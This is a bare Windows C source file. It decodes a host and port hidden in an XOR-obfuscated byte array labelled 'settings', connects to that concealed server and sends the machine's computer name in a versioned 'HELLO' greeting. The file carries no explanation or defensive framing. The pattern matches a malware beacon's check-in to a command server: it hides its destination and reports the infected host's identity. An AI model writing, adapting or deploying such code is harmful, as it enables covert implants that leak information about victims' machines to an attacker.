#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>

static unsigned char settings[] = {
    0x44, 0x4e, 0x81, 0x2f, 0x28, 0x17, 0x59, 0x74, 0xd9, 0x50, 0x4e, 0xae, 0xd7, 0xdc, 0x2e, 0x23,
    0xad, 0x8b, 0xda, 0x77, 0x8f, 0xd3, 0x62, 0x8d, 0x7f, 0xcb, 0xd0, 0x32, 0xe3, 0xf4, 0x29, 0xe0,
    0x50, 0xeb, 0x53, 0x56, 0xc6, 0x92, 0x74, 0xb7, 0x89, 0x4f, 0x69, 0x16, 0xbb, 0xa1, 0xf8, 0x40,
    0xad, 0x34, 0xa0, 0xa8, 0x48, 0xf0, 0xb5, 0x5c };

static void decode(unsigned char *p, unsigned n, unsigned key)
{
    unsigned i;
    for (i = 0; i < n; i++) {
        key = key * 0x343fd + 0x269ec3;
        p[i] ^= key >> 24;
    }
}
int main(void)
{
    const char *host = (const char *)settings, *port;
    struct addrinfo hints = { 0 }, *at = NULL;
    char name[64] = "", line[128];
    DWORD n = sizeof name;
    WSADATA w;
    SOCKET s;
    decode(settings, sizeof settings, 0x5eed);
    port = host + strlen(host) + 1;
    GetComputerNameA(name, &n);
    WSAStartup(0x202, &w);
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, port, &hints, &at))
        return 1;
    s = socket(at->ai_family, at->ai_socktype, 0);
    if (connect(s, at->ai_addr, (int)at->ai_addrlen))
        return 2;
    send(s, line, wsprintfA(line, "HELLO %s 2.9\r\n", name), 0);
    n = recv(s, line, sizeof line, 0);
    puts(n ? "connected" : "closed");
    return 0;
}
